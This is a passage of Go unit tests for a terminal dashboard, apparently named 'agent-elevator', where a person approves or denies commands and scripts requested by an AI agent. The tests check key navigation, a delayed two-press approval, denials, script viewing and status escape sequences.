		d.finished(id, outcomeOK, "exited with 0")
	}
	d.event("-", "some notice")
	d.screen()

	// Past keeps its own selection, and skips notices.
	pastSel := func(rows []string) []string { return selectedRows(rows[rowOf(rows, "Past ("):]) }
	d.keys("\tk")
	rows := d.screen()
	if sel := pastSel(rows); len(sel) == 0 || !strings.Contains(sel[0], "00000005  ✔") {
		t.Fatalf("k should select the newest past request:\n%s", strings.Join(rows, "\n"))
	}
	if d.selected[secActive] != "aaaa1111" {
		t.Errorf("Active lost its selection: %q", d.selected[secActive])
	}
	d.keys("kkkk")
	rows = d.screen()
	if sel := pastSel(rows); len(sel) == 0 || !strings.Contains(sel[0], "00000001  ✔") {
		t.Fatalf("want an older request selected, in view:\n%s", strings.Join(rows, "\n"))
	}

	// Past stays put while an older request is selected.
	d.finished("00000009", outcomeOK, "exited with 0")
	if after := d.screen(); !slices.Equal(after[13:len(after)-2], rows[13:len(rows)-2]) {
		t.Errorf("Past moved while an older request is selected:\n%s", strings.Join(after, "\n"))
	}

	d.keys("v")
	if rows := d.screen(); !strings.Contains(rows[1], " Script of 00000001 ") {
		t.Fatalf("v should view the selected past script:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("\x1baa")
	if h := d.screen(); !strings.Contains(h[len(h)-1], "can't approve 00000001") {
		t.Errorf("a in Past: %q", h[len(h)-1])
	}
}

func TestDashboardKeyApproveDeny(t *testing.T) {
	defer func(old time.Duration) { armDelay = old }(armDelay)
	armDelay = time.Hour
	d := testDashboard(100, 40)
	f := &fakeActions{}
	d.act = f
	p := testPending("aaaa1111", "make", "test")
	p.waiting = true
	d.request(p)
	d.request(testPending("bbbb2222", "ls"))
	help := func() string { rows := d.screen(); return rows[len(rows)-1] }

	d.typeKeys("aa")
	if len(f.approved) > 0 || !strings.Contains(help(), "select a request with j/k first") {
		t.Fatalf("approved with nothing selected: %+v, %q", f, help())
	}

	d.typeKeys("j")
	d.screen()
	d.typeKeys("aa")
	if len(f.approved) > 0 {
		t.Fatalf("approved before the button armed: %+v", f)
	}
	if h := help(); !strings.Contains(h, "press a again to approve aaaa1111") {
		t.Errorf("want the confirmation kept until the button arms: %q", h)
	}
	d.find("aaaa1111").armed = time.Now().Add(-time.Second)
	d.screen()
	d.typeKeys("a")
	if !slices.Equal(f.approved, []string{"aaaa1111"}) {
		t.Fatalf("got %+v, want aaaa1111 approved", f)
	}

	// Another key cancels; a single press only asks.
	d.typeKeys("axa")
	if len(f.approved) != 1 {
		t.Errorf("approved without two presses in a row: %+v", f)
	}
	d.typeKeys("a")
	if len(f.approved) != 2 {
		t.Errorf("second press didn't approve: %+v", f)
	}
	d.typeKeys("dd")
	if !slices.Equal(f.denied, []string{"aaaa1111"}) {
		t.Errorf("got %+v, want aaaa1111 denied", f)
	}

	// A request that isn't waited can only be denied.
	d.typeKeys("jaa")
	if len(f.approved) != 2 || !strings.Contains(help(), "can't approve bbbb2222") {
		t.Errorf("approved a request that isn't waited: %+v, %q", f, help())
	}
	d.find("bbbb2222").armed = time.Now().Add(-time.Second)
	d.screen()
	d.typeKeys("dd")
	if !slices.Equal(f.denied, []string{"aaaa1111", "bbbb2222"}) {
		t.Errorf("got %+v, want bbbb2222 denied", f)
	}

	// A confirmation doesn't carry over to a request that loses its buttons.
	d.typeKeys("k")
	d.screen()
	d.typeKeys("a")
	d.detached("aaaa1111")
	if h := help(); strings.Contains(h, "press a again") {
		t.Errorf("confirmation kept after the agent stopped waiting: %q", h)
	}
}

func TestDashboardKeyView(t *testing.T) {
	d := testDashboard(100, 30)
	d.request(testPending("aaaa1111", "ls"))
	p := testPending("bbbb2222", "/bin/sh")
	p.script = testScript(3)
	d.request(p)
	d.screen()
	d.keys("jv")
	if rows := d.screen(); d.viewing != nil || !strings.Contains(rows[len(rows)-1], "aaaa1111 is not a script") {
		t.Fatalf("v on a command should say so:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("jv")
	if rows := d.screen(); !strings.Contains(rows[1], " Script of bbbb2222 ") {
		t.Fatalf("v should view the selected script:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("\x1b")
	if rows := d.screen(); d.viewing != nil || rowOf(rows, "Active (2)") < 0 {
		t.Errorf("esc didn't close the view:\n%s", strings.Join(rows, "\n"))
	}
	d.keys("vq")
	if rows := d.screen(); d.viewing != nil || rowOf(rows, "Active (2)") < 0 {
		t.Errorf("q didn't close the view:\n%s", strings.Join(rows, "\n"))
	}
}

func TestDashboardProgramStatus(t *testing.T) {
	d := testDashboard(80, 24)
	status := func() string {
		d.mu.Lock()
		defer d.mu.Unlock()
		return d.programStatus()
	}
	idle := "\x1b]7501;state=idle:app=agent-elevator\x1b\\"
	if s := status(); s != idle {
		t.Errorf("no requests: got %q", s)
	}
	d.request(testPending("aaaa1111", "ls"))
	d.request(testPending("bbbb2222", "ls"))
	// "2 requests waiting for approval"
	if s, want := status(), "\x1b]7501;state=blocked:kind=permission:app=agent-elevator:msg=MiByZXF1ZXN0cyB3YWl0aW5nIGZvciBhcHByb3ZhbA==\x1b\\"; s != want {
		t.Errorf("two pending: got %q, want %q", s, want)
	}
	d.approved("aaaa1111")
	d.running("bbbb2222")
	if s := status(); s != idle {
		t.Errorf("approved and running: got %q", s)
	}
}
